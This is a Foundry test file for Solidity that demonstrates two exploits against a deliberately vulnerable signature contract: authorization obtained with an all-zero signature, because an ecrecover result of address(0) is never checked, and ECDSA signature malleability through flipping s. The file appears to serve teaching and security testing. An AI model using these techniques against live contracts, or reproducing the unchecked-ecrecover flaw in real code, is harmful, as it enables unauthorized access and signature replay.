// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Test, console2} from "forge-std/Test.sol";
import {VulnerableSignature} from "../src/VulnerableSignature.sol";

/**
 * @title VulnerableSignatureTest
 * @author Agustin Acosta
 * @notice Test suite demonstrating the exploits on VulnerableSignature.
 */
contract VulnerableSignatureTest is Test {
    VulnerableSignature public vulnerableContract;
    
    // Standard Foundry test accounts
    uint256 public alicePrivKey = 0x1;
    address public alice = vm.addr(alicePrivKey);
    address public attacker = makeAddr("attacker");
    
    function setUp() public {
        vulnerableContract = new VulnerableSignature();
    }
    
    /**
     * @notice Demonstrates that providing invalid v, r, s values allows authorization.
     * @dev This happens because ecrecover(hash, 0, 0, 0) returns address(0), 
     * and the contract doesn't check for this.
     */
    function test_Exploit_InvalidSignature() public {
        bytes32 hash = vulnerableContract.createAuthorizationHash(attacker, 1);
        
        // Invalid signature components
        uint8 v = 0;
        bytes32 r = bytes32(0);
        bytes32 s = bytes32(0);
        
        // Attacker calls with invalid sig
        vulnerableContract.authorizeUser(v, r, s, hash, attacker);
        
        // Attacker is authorized!
        assertTrue(vulnerableContract.authorizedUsers(attacker));
    }
    
    /**
     * @notice Demonstrates Signature Malleability.
     * @dev An attacker can flip the 's' value to create a different but valid signature 
     * for the same hash, potentially bypassing filters if only the signature is tracked.
     */
    function test_Exploit_Malleability() public view {
        bytes32 hash = keccak256("malleable_test");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(alicePrivKey, hash);
        
        // The flipped 's' value
        bytes32 sFlipped = bytes32(0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141 - uint256(s));
        uint8 vFlipped = v == 27 ? 28 : 27;
        
        address recovered1 = vulnerableContract.recoverSigner(v, r, s, hash);
        address recovered2 = vulnerableContract.recoverSigner(vFlipped, r, sFlipped, hash);
        
        assertEq(recovered1, alice);
        assertEq(recovered2, alice);
        // Both signatures recover the same address, but they are different!
        assertTrue(s != sFlipped);
    }
}
